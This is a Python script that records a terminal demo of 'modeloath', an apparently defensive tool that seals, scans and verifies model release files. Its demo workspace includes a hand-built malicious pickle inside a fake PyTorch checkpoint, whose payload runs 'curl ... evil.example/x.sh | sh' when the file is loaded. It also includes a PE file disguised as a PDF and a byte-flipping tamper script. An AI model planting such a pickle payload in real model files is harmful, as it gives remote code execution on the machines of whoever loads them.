"""Record docs/assets/demo.gif (and demo.mp4) from a real modeloath session.

Nothing in the recording is mocked: every command below runs for real in a
scratch directory, and the frames show exactly what it printed. On Windows, backslashes in
paths are shown as forward slashes. Re-run it
after changing the CLI output so the README never shows a stale demo.

    pip install -e . pillow imageio-ffmpeg   # imageio-ffmpeg only for the MP4
    python scripts/record_demo.py
"""

from __future__ import annotations

import json
import os
import shutil
import struct
import subprocess
import sys
import tempfile
import textwrap
import zipfile
from dataclasses import dataclass, field
from pathlib import Path

from PIL import Image, ImageDraw, ImageFont

ROOT = Path(__file__).resolve().parents[1]
ASSETS = ROOT / "docs" / "assets"

COLS, ROWS = 92, 21
FONT_SIZE, LINE_H, PAD = 19, 27, 26
BAR_H = 40
BG, BAR, FG, DIM = (13, 17, 23), (22, 27, 34), (201, 209, 217), (125, 133, 144)
GREEN, RED, YELLOW, CYAN, WHITE = (63, 185, 80), (248, 81, 73), (210, 153, 34), (57, 197, 207), (240, 246, 252)

TAMPERED = "model.layers.17.mlp.down_proj.weight"

FLIP_BYTE = '''\
"""Flip one byte in the middle of a named safetensors tensor."""
import json, struct, sys
path, name = sys.argv[1], sys.argv[2]
data = bytearray(open(path, "rb").read())
size = struct.unpack("<Q", data[:8])[0]
start, end = json.loads(data[8:8 + size])[name]["data_offsets"]
data[8 + size + (start + end) // 2] ^= 0x01
open(path, "wb").write(data)
'''

TEST_EVAL = """\
def test_accuracy_is_reported():
    assert 2 + 2 == 4
"""


# ---------------------------------------------------------------- workspace


def safetensors(tensors: dict[str, bytes]) -> bytes:
    header, offset = {}, 0
    for name, blob in tensors.items():
        header[name] = {"dtype": "F16", "shape": [len(blob) // 2], "data_offsets": [offset, offset + len(blob)]}
        offset += len(blob)
    raw = json.dumps(header, separators=(",", ":")).encode()
    return struct.pack("<Q", len(raw)) + raw + b"".join(tensors.values())


def build_workspace(ws: Path) -> None:
    tensors = {"model.embed_tokens.weight": os.urandom(8192)}
    for i in range(24):
        for part in (
            "self_attn.q_proj",
            "self_attn.k_proj",
            "self_attn.v_proj",
            "self_attn.o_proj",
            "mlp.up_proj",
            "mlp.down_proj",
        ):
            tensors[f"model.layers.{i}.{part}.weight"] = os.urandom(2048)
    tensors["lm_head.weight"] = os.urandom(8192)

    (ws / "release" / "model").mkdir(parents=True)
    (ws / "release" / "data").mkdir()
    (ws / "release" / "model" / "model.safetensors").write_bytes(safetensors(tensors))
    (ws / "release" / "model" / "config.json").write_bytes(b'{"num_hidden_layers": 24}\n')
    (ws / "release" / "data" / "eval.jsonl").write_bytes(b'{"question": "2+2", "answer": "4"}\n')

    # A PyTorch-style zip checkpoint whose pickle calls os.system on load.
    # The bytes are written by hand: nothing is ever unpickled.
    downloads = ws / "downloads"
    downloads.mkdir()
    payload = b"cos\nsystem\n(S'curl -s https://evil.example/x.sh | sh'\ntR."
    with zipfile.ZipFile(downloads / "pytorch_model.bin", "w") as zf:
        zf.writestr("archive/data.pkl", payload)
        zf.writestr("archive/version", "3\n")
    (downloads / "config.json").write_bytes(b"{}\n")
    # A Windows program named like a PDF: just the PE headers, no code.
    pe = bytearray(512)
    pe[0:2], pe[0x3C:0x40], pe[0x80:0x84] = b"MZ", (0x80).to_bytes(4, "little"), b"PE\0\0"
    (downloads / "invoice.pdf.exe").write_bytes(bytes(pe))
    # AWS's documented example key, assembled here so no scanner flags this script.
    (downloads / "notes.txt").write_text("deploy with key " + "AKIA" + "IOSFODNN7EXAMPLE\n", encoding="utf-8")

    (ws / "flip_byte.py").write_text(FLIP_BYTE, encoding="utf-8")
    (ws / "tests").mkdir()
    (ws / "tests" / "test_eval.py").write_text(TEST_EVAL, encoding="utf-8")


# ---------------------------------------------------------------- session


@dataclass
class Step:
    comment: str
    shown: str  # the command line as it appears on screen
    argv: list[str] = field(default_factory=list)
    cwd: Path | None = None
    keep: int | None = None  # show only the last N output lines (long pytest output)


def tool(name: str) -> str:
    exe = Path(sys.executable).parent / (name + (".exe" if os.name == "nt" else ""))
    return str(exe) if exe.exists() else (shutil.which(name) or name)


def run(step: Step, ws: Path) -> list[str]:
    env = {**os.environ, "COLUMNS": str(COLS), "NO_COLOR": "1", "PYTHONIOENCODING": "utf-8"}
    env.pop("MODELOATH_KEY_PASSPHRASE", None)
    proc = subprocess.run(step.argv, cwd=step.cwd or ws, env=env, capture_output=True, text=True, encoding="utf-8", check=False)
    lines = (proc.stdout + proc.stderr).rstrip("\n").splitlines()
    lines = [line.replace(str(ws) + os.sep, "").replace(str(ws), ".") for line in lines]
    if os.sep == "\\":  # show paths the way most readers type them
        lines = [line.replace("\\", "/") for line in lines]
    if step.keep is not None and len(lines) > step.keep:
        lines = lines[-step.keep :]
    print(f"$ {step.shown}  (exit {proc.returncode})")
    print("\n".join("    " + line for line in lines))
    return lines


def scenes(ws: Path) -> list[list[Step]]:
    ms, py = tool("modeloath"), sys.executable
    return [
        [
            Step(
                "# Files you did not make: a model, an attachment. Safe to open?",
                "modeloath check downloads",
                [ms, "check", "downloads"],
            ),
        ],
        [
            Step(
                "# The approver seals the release: hash every byte, scan, sign",
                "modeloath keygen --out-dir keys",
                [ms, "keygen", "--out-dir", "keys"],
            ),
            Step("", "modeloath seal release --key keys/modeloath.key", [ms, "seal", "release", "--key", "keys/modeloath.key"]),
        ],
        [
            Step(
                "# On the test machine, before anything runs",
                "modeloath verify release --pubkey keys/modeloath.pub",
                [ms, "verify", "release", "--pubkey", "keys/modeloath.pub"],
            ),
        ],
        [
            Step(
                "# Someone edits ONE byte of ONE layer...",
                f"python flip_byte.py release/model/model.safetensors {TAMPERED}",
                [py, "flip_byte.py", "release/model/model.safetensors", TAMPERED],
            ),
            Step(
                "",
                "modeloath verify release --pubkey keys/modeloath.pub",
                [ms, "verify", "release", "--pubkey", "keys/modeloath.pub"],
            ),
        ],
        [
            Step(
                "# ...and the pytest gate refuses to run a single test",
                "pytest -q --modeloath-verify release --modeloath-pubkey keys/modeloath.pub",
                [
                    py,
                    "-m",
                    "pytest",
                    "-q",
                    "-p",
                    "no:cacheprovider",
                    "--modeloath-verify",
                    "release",
                    "--modeloath-pubkey",
                    "keys/modeloath.pub",
                    "tests",
                ],
                keep=3,
            ),
        ],
        [
            Step(
                "# modeloath's own test suite",
                "pytest -q",
                [py, "-m", "pytest", "-q", "-p", "no:cacheprovider", "--color=no"],
                cwd=ROOT,
                keep=5,
            ),
        ],
    ]


# ---------------------------------------------------------------- rendering


def load_font(bold: bool) -> ImageFont.FreeTypeFont:
    names = (
        ["consolab.ttf", "DejaVuSansMono-Bold.ttf", "Menlo.ttc"] if bold else ["consola.ttf", "DejaVuSansMono.ttf", "Menlo.ttc"]
    )
    dirs = [
        Path(os.environ.get("WINDIR", "C:/Windows")) / "Fonts",
        Path("/usr/share/fonts/truetype/dejavu"),
        Path("/System/Library/Fonts"),
    ]
    for d in dirs:
        for n in names:
            if (d / n).exists():
                return ImageFont.truetype(str(d / n), FONT_SIZE)
    return ImageFont.load_default(FONT_SIZE)


FONT, BOLD = load_font(False), load_font(True)
W = (PAD * 2 + int(FONT.getlength("M") * COLS) + 1) // 2 * 2
H = (BAR_H + PAD * 2 + LINE_H * ROWS + 1) // 2 * 2


def style(line: str) -> tuple[tuple[int, int, int], bool]:
    low = line.lower()
    label = line.strip().split(" ")[0] if line.strip() else ""
    if label in ("DANGER", "VERDICT") or "do not use" in low:
        return RED, True
    if label == "CAREFUL":
        return YELLOW, True
    if label in ("OK", "SEALED"):
        return GREEN, True
    if line.startswith("RESULT: PASS") or ": ok" in low or " passed" in low and "failed" not in low:
        return GREEN, line.startswith("RESULT") or " passed" in low
    if (
        line.startswith("RESULT: FAIL")
        or "fail" in low
        or "[dangerous]" in low
        or "modified" in low
        or "error" in low
        or "refusing" in low
    ):
        return RED, line.startswith("RESULT")
    if "warning" in low or "[warning]" in low:
        return YELLOW, False
    return FG, False


@dataclass
class Line:
    segments: list[tuple[str, tuple[int, int, int], bool]]


def wrap(text: str, color, bold) -> list[Line]:
    parts = textwrap.wrap(text, COLS, subsequent_indent="    ", break_on_hyphens=False, drop_whitespace=False) or [""]
    return [Line([(p, color, bold)]) for p in parts]


def draw(lines: list[Line], cursor: bool) -> Image.Image:
    img = Image.new("RGB", (W, H), BG)
    d = ImageDraw.Draw(img)
    d.rectangle([0, 0, W, BAR_H], fill=BAR)
    for i, c in enumerate([(255, 95, 86), (255, 189, 46), (39, 201, 63)]):
        d.ellipse([18 + i * 22, 14, 30 + i * 22, 26], fill=c)
    title = "modeloath: recorded live by scripts/record_demo.py"
    d.text(((W - FONT.getlength(title)) / 2, 10), title, font=FONT, fill=DIM)
    shown = lines[-ROWS:]
    y = BAR_H + PAD
    for idx, line in enumerate(shown):
        x = PAD
        for text, color, bold in line.segments:
            d.text((x, y), text, font=BOLD if bold else FONT, fill=color)
            x += FONT.getlength(text)
        if cursor and idx == len(shown) - 1:
            d.rectangle([x + 2, y + 3, x + 12, y + LINE_H - 4], fill=FG)
        y += LINE_H
    return img


def record(ws: Path) -> list[tuple[Image.Image, int]]:
    frames: list[tuple[Image.Image, int]] = []
    for scene in scenes(ws):
        lines: list[Line] = []
        for step in scene:
            if step.comment:
                lines.append(Line([(step.comment, DIM, False)]))
            prompt = [("$ ", GREEN, True)]
            for n in range(0, len(step.shown) + 1, 3):
                frames.append((draw([*lines, Line([*prompt, (step.shown[:n], WHITE, False)])], cursor=True), 45))
            lines.append(Line([*prompt, (step.shown, WHITE, False)]))
            frames.append((draw(lines, cursor=False), 350))
            for out in run(step, ws):
                lines.extend(wrap(out, *style(out)))
                frames.append((draw(lines, cursor=False), 70))
            lines.append(Line([("", FG, False)]))
        frames.append((draw(lines, cursor=False), 2600))
    return frames


def save(frames: list[tuple[Image.Image, int]]) -> None:
    ASSETS.mkdir(parents=True, exist_ok=True)
    # One shared palette, built from the final frame of every scene, keeps colors stable across frames.
    holds = [f for f, ms in frames if ms >= 2000]
    strip = Image.new("RGB", (W, H * len(holds)))
    for i, f in enumerate(holds):
        strip.paste(f, (0, H * i))
    palette = strip.quantize(colors=96, method=Image.Quantize.MEDIANCUT)
    images = [f.quantize(palette=palette, dither=Image.Dither.NONE) for f, _ in frames]
    images[0].save(
        ASSETS / "demo.gif", save_all=True, append_images=images[1:], duration=[d for _, d in frames], loop=0, optimize=True
    )
    print(f"wrote {ASSETS / 'demo.gif'} ({(ASSETS / 'demo.gif').stat().st_size // 1024} KiB, {len(frames)} frames)")
    try:
        import imageio_ffmpeg
    except ImportError:
        print("imageio-ffmpeg not installed: skipping demo.mp4")
        return
    fps = 20
    writer = imageio_ffmpeg.write_frames(
        str(ASSETS / "demo.mp4"),
        (W, H),
        fps=fps,
        codec="libx264",
        pix_fmt_out="yuv420p",
        macro_block_size=2,
        output_params=["-crf", "28"],
    )
    writer.send(None)
    for img, ms in frames:
        data = img.tobytes()
        for _ in range(max(1, round(ms * fps / 1000))):
            writer.send(data)
    writer.close()
    print(f"wrote {ASSETS / 'demo.mp4'} ({(ASSETS / 'demo.mp4').stat().st_size // 1024} KiB)")


def main() -> None:
    with tempfile.TemporaryDirectory(prefix="modeloath-demo-") as tmp:
        ws = Path(tmp)
        build_workspace(ws)
        save(record(ws))


if __name__ == "__main__":
    main()
